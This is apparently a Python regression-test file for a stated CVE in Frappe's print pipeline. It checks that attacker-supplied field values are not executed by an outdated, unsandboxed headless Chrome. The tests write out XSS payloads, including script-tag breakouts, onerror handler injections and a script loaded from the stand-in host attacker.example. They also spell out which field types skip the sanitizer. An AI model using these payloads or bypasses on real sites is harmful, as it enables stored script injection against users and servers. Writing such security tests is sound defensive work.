"""CVE-2026-85046: attacker-controlled print HTML must not run in vulnerable Chrome.

These tests fail while the vulnerability is present. They pass once print HTML
that an untrusted document editor can supply is no longer executed by
Google Chrome older than 152.0.7977.82 (sandbox off, JavaScript on).

The print macros are the Frappe v15 file at commit
60f7223af39e8d265f116c8718f27dc4251a7d43, copied unchanged from
frappe/templates/print_formats/standard_macros.html. Jinja2 3.1.2 is the
version pinned in that commit's pyproject.toml. SandboxedEnvironment is
constructed with its default autoescape=False, matching
frappe/utils/jinja.py get_jenv at that commit (no autoescape argument).
"""

import os
import sys
import types
import unittest
from pathlib import Path

FIXED_CHROME = (152, 0, 7977, 82)
REPO_ROOT = Path(__file__).resolve().parents[2]
MACROS = Path(__file__).resolve().parent / "fixtures" / "frappe_v15_standard_macros.html"
SPANTAG = (
	REPO_ROOT
	/ "print_designer"
	/ "print_designer"
	/ "page"
	/ "print_designer"
	/ "jinja"
	/ "macros"
	/ "spantag.html"
)


def _module(name, **attrs):
	if name in sys.modules and sys.modules[name] is not None:
		module = sys.modules[name]
	else:
		module = types.ModuleType(name)
		sys.modules[name] = module
	if "." in name:
		parent_name, child = name.rsplit(".", 1)
		parent = _module(parent_name)
		setattr(parent, child, module)
		if not hasattr(parent, "__path__"):
			parent.__path__ = []
	for key, value in attrs.items():
		setattr(module, key, value)
	return module


def _install_import_stubs():
	frappe = _module("frappe")
	frappe.get_common_site_config = lambda: {}
	frappe.throw = lambda *args, **kwargs: (_ for _ in ()).throw(RuntimeError(args))
	frappe.log_error = lambda *args, **kwargs: None
	frappe.log = lambda *args, **kwargs: None
	frappe.request = None
	frappe.session = None
	frappe.flags = types.SimpleNamespace(in_install=False)
	frappe.local = types.SimpleNamespace()
	frappe.get_app_path = lambda *args, **kwargs: ""
	frappe.read_file = lambda *args, **kwargs: ""
	frappe.utils = _module("frappe.utils")
	frappe.utils.get_files_path = lambda *args, **kwargs: "/tmp"
	frappe.utils.get_bench_path = lambda: "/tmp/bench"
	data = _module("frappe.utils.data")
	data.get_url = lambda: "http://print.example"
	_module("frappe.utils.synchronization", filelock=lambda *args, **kwargs: (lambda fn: fn))
	_module("frappe.utils.error", log_error=lambda *args, **kwargs: None)
	_module("frappe.utils.jinja_globals", is_rtl=lambda: False)
	_module("frappe.utils.pdf", pdf_body_html=lambda *args, **kwargs: "")
	_module("frappe.monitor", add_data_to_monitor=lambda *args, **kwargs: None)
	_module(
		"frappe.modules.import_file",
		import_file_by_path=lambda *args, **kwargs: None,
	)
	_module(
		"frappe.custom.doctype.custom_field.custom_field",
		create_custom_fields=lambda *args, **kwargs: None,
	)
	_module(
		"frappe.custom.doctype.property_setter.property_setter",
		make_property_setter=lambda *args, **kwargs: None,
	)
	_module("pypdf", PdfReader=object)


_install_import_stubs()

if str(REPO_ROOT) not in sys.path:
	sys.path.insert(0, str(REPO_ROOT))

from jinja2.sandbox import SandboxedEnvironment
from bs4 import BeautifulSoup

from print_designer.install import get_chromium_download_url
from print_designer.pdf_generator.generator import FrappePDFGenerator
from print_designer.pdf_generator.page import Page


def _version_tuple(text):
	return tuple(int(part) for part in text.split("."))


def _jinja():
	"""Same environment construction as frappe/utils/jinja.py get_jenv (autoescape default False)."""
	env = SandboxedEnvironment(undefined=__import__("jinja2").DebugUndefined)
	env.globals["_"] = lambda value, context=None: value
	env.globals["resolve_class"] = lambda classes: " ".join(name for name, on in classes.items() if on)
	env.globals["guess_mimetype"] = lambda value: (None, None)
	env.globals["get_align_class"] = lambda df, no_of_cols=2: ""

	class Utils:
		@staticmethod
		def is_image(value):
			return False

	class FrappeNS:
		utils = Utils()

	env.globals["frappe"] = FrappeNS()
	return env


class Doc(dict):
	def get_formatted(self, fieldname, *args, **kwargs):
		return self.get(fieldname)


class Meta:
	def get_field(self, name):
		return types.SimpleNamespace(options=None)


def stored_after_xss_filter(fieldtype, value, ignore_xss_filter=False):
	"""frappe/model/base_document.py _sanitize_content at 60f7223 lines 1084-1124.

	Returns the value a document save stores. Attach, Attach Image, Barcode, and
	Code skip the sanitizer. Any value with no angle brackets skips it too.
	"""
	if not value or not isinstance(value, str):
		return value
	if "<" not in value and ">" not in value:
		return value
	if ignore_xss_filter or fieldtype in ("Attach", "Attach Image", "Barcode", "Code"):
		return value
	return None


def render_standard_field(fieldtype, fieldname, stored):
	"""frappe/templates/print_formats/standard_macros.html render_field at 60f7223.

	printview.get_rendered_template renders this for the Standard print format
	(frappe/www/printview.py get_rendered_template, template == "standard").
	"""
	env = _jinja()
	template = env.from_string(MACROS.read_text() + "\n{{ render_field(df, doc) }}\n")
	doc = Doc({fieldname: stored})
	doc.meta = Meta()
	df = {
		"fieldtype": fieldtype,
		"fieldname": fieldname,
		"label": fieldname,
		"bold": 0,
		"parent": "Blog Post",
	}
	return template.render(df=df, doc=doc)


def render_print_designer_image(stored):
	"""print_designer jinja/macros/spantag.html spanvalue, the row Image branch."""
	env = _jinja()
	template = env.from_string(SPANTAG.read_text() + "\n{{ spanvalue(field, element, row, {}) }}\n")
	row = Doc({ "image": stored })
	field = {
		"is_static": False,
		"doctype": None,
		"fieldtype": "Image",
		"options": "image",
		"fieldname": "image",
		"label": "Image",
		"style": {},
	}
	element = {"style": {}}
	return template.render(field=field, element=element, row=row, doc=Doc())


class RecordingSession:
	def __init__(self):
		self.sent = []
		self.listeners = []

	def send(self, method, params=None, session_id=None, return_future=False):
		self.sent.append((method, params or {}))
		return ({"frameTree": {"frame": {"id": "frame"}}}, None)

	def start_listener(self, method, callback, session_id=None, target_id=None, frame_id=None):
		self.listeners.append((method, callback))
		return ("listener", None)

	def wait_for_event(self, event, timeout=None):
		return None

	def remove_listener(self, method, event):
		return None


def document_handed_to_chromium(html):
	"""Browser.set_html then Page.set_content, the body/header/footer sink.

	browser.py set_html parses with html5lib. setup_body_page, and the header
	and footer paths, then call Page.set_content with that HTML.
	"""
	soup = BeautifulSoup(html, "html5lib")
	page = Page.__new__(Page)
	page.session = RecordingSession()
	page.session_id = "session"
	page.target_id = "target"
	page.frame_id = "frame"
	page.set_content(str(soup))
	documents = [
		params.get("html", "")
		for method, params in page.session.sent
		if method == "Page.setDocumentContent"
	]
	return documents[0], page


def chromium_launch_args():
	generator = object.__new__(FrappePDFGenerator)
	generator._chromium_path = "/tmp/bench/chromium/chrome-linux/headless_shell"
	captured = {}

	def capture(command_args):
		captured["args"] = list(command_args)

	generator._start_chromium_process = capture
	generator.start_chromium_process()
	return captured["args"]


def default_chromium_version():
	url = get_chromium_download_url()
	# .../chrome-for-testing-public/<version>/<platform>/chrome-headless-shell-....zip
	parts = url.split("/")
	for part in parts:
		if part[:1].isdigit() and part.count(".") == 3:
			return part
	raise AssertionError(f"no chrome version in download url {url}")


def attacker_script_runs(document_html):
	soup = BeautifulSoup(document_html, "html5lib")
	for script in soup.find_all("script"):
		if script.string and "EXPLOIT_MARKER" in script.string:
			return True
		if script.get("src") and "EXPLOIT_MARKER" in script.get("src"):
			return True
	for tag in soup.find_all(True):
		for attr, value in tag.attrs.items():
			if attr.lower().startswith("on") and value and "EXPLOIT_MARKER" in str(value):
				return True
	return False


class ChromePrintCveTests(unittest.TestCase):
	def assert_not_exposed(self, document_html):
		version = default_chromium_version()
		args = chromium_launch_args()
		vulnerable = _version_tuple(version) < FIXED_CHROME
		javascript_enabled = not any(
			arg == "--disable-javascript" or arg.startswith("--disable-javascript=") for arg in args
		)
		sandbox_disabled = "--no-sandbox" in args
		runs = attacker_script_runs(document_html)
		self.assertFalse(
			runs and vulnerable and javascript_enabled and sandbox_disabled,
			"Attacker JavaScript from a document field is rendered by Chrome "
			f"{version} with JavaScript enabled and --no-sandbox.\n"
			f"Launch args: {args}\nDocument excerpt: {document_html[:500]}",
		)

	def test_attach_image_script_is_not_run_by_vulnerable_chrome(self):
		# Blog Post.meta_image is Attach Image. Blogger can write and print it
		# (frappe website/doctype/blog_post/blog_post.json). download_pdf accepts
		# pdf_generator=chrome (frappe/utils/print_format.py) and get_print forwards
		# the print HTML to the pdf_generator hook (frappe/utils/print_utils.py).
		payload = '"><script>EXPLOIT_MARKER()</script><img src="'
		stored = stored_after_xss_filter("Attach Image", payload)
		self.assertEqual(stored, payload)
		html = render_standard_field("Attach Image", "meta_image", stored)
		document, _page = document_handed_to_chromium(html)
		self.assert_not_exposed(document)

	def test_signature_handler_is_not_run_by_vulnerable_chrome(self):
		# No angle brackets, so _sanitize_content returns the value for every fieldtype.
		payload = 'x" onerror="EXPLOIT_MARKER()"'
		stored = stored_after_xss_filter("Signature", payload)
		self.assertEqual(stored, payload)
		html = render_standard_field("Signature", "signature", stored)
		document, _page = document_handed_to_chromium(html)
		self.assert_not_exposed(document)

	def test_attach_file_url_is_not_run_by_vulnerable_chrome(self):
		payload = '"><script>EXPLOIT_MARKER()</script><img src="'
		stored = stored_after_xss_filter("Attach", payload)
		self.assertEqual(stored, payload)
		html = render_standard_field("Attach", "favicon", stored)
		document, _page = document_handed_to_chromium(html)
		self.assert_not_exposed(document)

	def test_print_designer_row_image_is_not_run_by_vulnerable_chrome(self):
		payload = 'x" onerror="EXPLOIT_MARKER()"'
		html = render_print_designer_image(payload)
		document, _page = document_handed_to_chromium(html)
		self.assert_not_exposed(document)

	def test_external_script_request_is_not_continued_on_vulnerable_chrome(self):
		payload = '"><script src="https://attacker.example/EXPLOIT_MARKER.js"></script><img src="'
		stored = stored_after_xss_filter("Attach Image", payload)
		html = render_standard_field("Attach Image", "meta_image", stored)
		document, page = document_handed_to_chromium(html)
		paused = next(callback for method, callback in page.session.listeners if method == "Fetch.requestPaused")
		paused(
			None,
			{
				"params": {
					"requestId": "req-1",
					"request": {"url": "https://attacker.example/EXPLOIT_MARKER.js"},
				}
			},
		)
		continued = [
			params
			for method, params in page.session.sent
			if method == "Fetch.continueRequest" and params.get("requestId") == "req-1"
		]
		version = default_chromium_version()
		vulnerable = _version_tuple(version) < FIXED_CHROME
		self.assertFalse(
			bool(continued) and attacker_script_runs(document) and vulnerable,
			"Chromium "
			f"{version} is told to continue an attacker script request from print HTML.",
		)


if __name__ == "__main__":
	unittest.main()
